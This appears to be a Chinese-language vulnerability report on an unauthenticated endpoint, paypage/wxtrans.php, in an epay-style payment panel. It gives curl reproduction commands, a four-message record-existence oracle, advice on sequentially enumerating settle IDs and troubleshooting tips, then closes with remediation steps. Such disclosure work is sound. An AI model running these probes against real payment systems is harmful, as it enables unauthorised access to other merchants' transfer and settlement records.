# paypage/wxtrans.php：零鉴权直读 transfer / settle 记录 + 四档错误文案构成记录存在性 oracle

## 0. 一句话

`paypage/wxtrans.php` 在部署版**零鉴权、零签名、零 Cookie** 可达，并且真实执行两条查询分支：

- `$DB->find('transfer','*',['biz_no'=>$id])`
- `$DB->find('settle','*',['id'=>$id])`

响应与离线模板**逐字节同 md5** ⇒ 不是拦截层兜底页，而是真实业务代码在跑。四档错误文案可直接判定任意 `biz_no` / 任意自增 `settle.id` 是否存在。

## 1. 前置条件

- 目标为彩虹易支付（epay）系 PHP 面板，`/paypage/wxtrans.php` 可达。
- 零账号 / 零 Cookie / 零会话 / 零签名。
- **不需要微信 UA**：`checkwechat()` 在 DB 查询之后（L45 晚于 L10/L23），前四档错误文案在它之前就返回。
- `curl -sk --noproxy '*'` 直连，串行 ≥2s（走代理会改写响应，是常见假阴性）。

## 2. 源码层面的执行路径（离线核对，用来解释线上回显）

```
L2   $is_defend = true;
L3   include './inc.php';        // 只 include ../includes/common.php，不加载 member.php，全文件无 islogin2
L6   $id = isset($_GET['id']) ? trim($_GET['id']) : exit('No id');
L7   $type 缺省 = 'transfer';
L9-13  transfer 分支：
       $DB->find('transfer','*',['biz_no'=>$id])
         → 无行          : "转账订单号不存在"
         → type!='wxpay' : "转账类型错误"
         → status==2     : "转账已失败，请重新提交！失败原因:" . $row['result']
         → empty(ext)    : "package_info不存在"
L22-33 settle 分支：
       $DB->find('settle','*',['id'=>$id])
         → 无行                     : "结算记录不存在"
         → transfer_no|channel 空   : "结算记录未发起转账"
         → transfer_status==2       : 回显 result
         → empty(transfer_ext)      : "package_info不存在"
L39-42 Channel::get(...) / Channel::getWeixin(...)
L45   if(!checkwechat()) showerror('请在微信客户端打开链接');   ← 在 DB 查询之后
```

`checkwechat()` = `strpos(UA,'MicroMessenger/')!==false && strpos(UA,'WindowsWechat')===false`。

`includes/lib/PdoHelper.php` 的 `_where/_select` 走 **PDO 命名参数**（`:id => $id`）⇒ **`id` 无 SQL 注入面**，别在这条路径上浪费时间。

## 3. 复现命令

```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 30 -H "User-Agent: $UA")

# ① 分支自证：不带 id → 5B "No id"
#    命中的意义 = 请求进了脚本本体（L6 的 exit），不是 nginx/CF 兜底页
curl "${C[@]}" "$H/paypage/wxtrans.php"; echo

# ② transfer 分支（未知 biz_no）
curl "${C[@]}" "$H/paypage/wxtrans.php?type=transfer&id=zzz_none_9f3a2"
#   → 1334B / md5 fd707e9ae970e333a94c68a0a02c6c31 / 「转账订单号不存在」

# ③ settle 分支（未知 id）
curl "${C[@]}" "$H/paypage/wxtrans.php?type=settle&id=99999"
#   → 1331B / md5 39055ad34c8ccc3e53eebd19ceb3eb27 / 「结算记录不存在」
```

## 4. 判据

### 4.1 主判据（一发定性）

`type=transfer&id=<随机串>` 返回 1334B、md5 `fd707e9a…`、正文含「转账订单号不存在」
**或** `type=settle&id=<不存在数>` 返回 1331B、md5 `39055ad3…`、正文含「结算记录不存在」
⇒ 零鉴权 DB 读取分支真实执行。

### 4.2 模板反算（决定性加固，强烈建议做）

用同源的 `paypage/error.php` 在本地替换 `$msg` / `$cdnpublic` 后计算 md5：

| 替换的 $msg | 本地计算 | 线上命中 |
|---|---|---|
| `转账订单号不存在` | 1334B / `fd707e9ae970e333a94c68a0a02c6c31` | 完全一致 |
| `结算记录不存在` | 1331B / `39055ad34c8ccc3e53eebd19ceb3eb27` | 完全一致 |

⇒ **线上部署版就是这一份源码**，`$DB->find` 分支真实执行（这条比"响应像业务"强得多，能直接排除 WAF/自定义错误页）。

### 4.3 UA 无关性（A/B 双 UA 对照）

同一 URL 用桌面 Chrome UA 与 `MicroMessenger/8.0.49` iPhone UA 各发一次，**六发全部同 md5**
⇒ `checkwechat()` 对前四档错误文案零影响，UA 不是观测门槛。

### 4.4 记录存在性 oracle（四档）

| 输入 | 回显 | 推论 |
|---|---|---|
| `type=transfer&id=<无行>` | 转账订单号不存在 | 该 `biz_no` 不存在 |
| `type=transfer&id=<有行但 type≠wxpay>` | 转账类型错误 | **该 `biz_no` 存在** |
| `type=transfer&id=<status=2 且有 result>` | 转账已失败…失败原因:<result> | 存在 + 带出失败原因 |
| `type=transfer&id=<ext 为空>` | package_info不存在 | 存在但 ext 空 |
| `type=settle&id=<无行>` | 结算记录不存在 | 该 id 不存在 |
| `type=settle&id=<存在但未发起转账>` | 结算记录未发起转账 | **该 id 存在** |
| `type=settle&id=<transfer_status=2>` | 回显 result | 存在 + 带出 result |
| `type=settle&id=<transfer_ext 空>` | package_info不存在 | 存在但 ext 空 |

⇒ 可对任意 `biz_no` / 任意 `settle.id` 做存在性判定；`settle.id` 为自增整数，**可顺序遍历**（一旦有行，`realmoney` / `transfer_date` / `endtime` / `transfer_no` / `transfer_channel` / `transfer_ext` 按 id 顺序全部可读）。

## 5. 影响边界（别夸大）

- **已坐实**：代码路径真实执行 + 零鉴权可达 + 存在性 oracle 可用。
- **未实证**：未取得任何真实 `pre_transfer` / `pre_settle` 行。本次 `settle` 在 `1..2,000,000` 抽样点全空（表为空或未启用结算）；`transfer` 的 `biz_no` 形如 `date("YmdHis").rand(11111,99999)`（19 位），**无枚举 oracle**。
- 因此「渲染他人金额/时间/package_info」「把 `package_info + mchId + appId` 交给 `WeixinJSBridge.requestMerchantTransfer`」属**已坐实代码路径下的待触发面**，不可写成已完成的数据泄露。

## 6. 与同目录 red.php 的差异（定级依据）

`paypage/red.php` 同类读取带 `md5(SYS_KEY…)` 签名闸，**本文件缺失该闸** ⇒ 典型"同目录漏加鉴权"，属实现缺陷而非设计如此。

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 404 / 大体积 SPA 兜底页 | 该实例没部署此文件，或路径前缀不同（试 `/paypage/wxtrans.php`、`/wxtrans.php`） |
| 直接返回「请在微信客户端打开链接」 | 说明 `checkwechat()` **在你这次请求前**执行了 ⇒ 该版本顺序不同；带上微信 UA 再试，或该实例已改版 |
| 返回 5B `No id` 但带 `id` 仍报同样错 | 参数名不是 `id`（部分改版用 `biz_no` / `orderid`），从收银台跳转链接或 JS 里确认 |
| 一直 200 但 body 是通用错误页、md5 与本地模板不符 | 被 WAF / 自定义 404 接管，或部署版已被改动 ⇒ 用「模板反算 md5 一致」这一条判定，不一致就别下结论 |
| 抽样几千个 settle.id 全空 | 表为空（新站/未启用结算），不是接口不通；用 md5 一致性先证明通道是通的 |
| 000 / TLS EOF | 走了代理；改 `--noproxy '*'` |

## 8. 处置建议

`paypage/wxtrans.php` 必须与 `red.php` 对齐：加签名闸（`md5(SYS_KEY + 参数)`）或登录态校验；存在性判定的四档文案应统一为单一模糊提示；`transfer.biz_no` 的随机段应使用密码学随机源。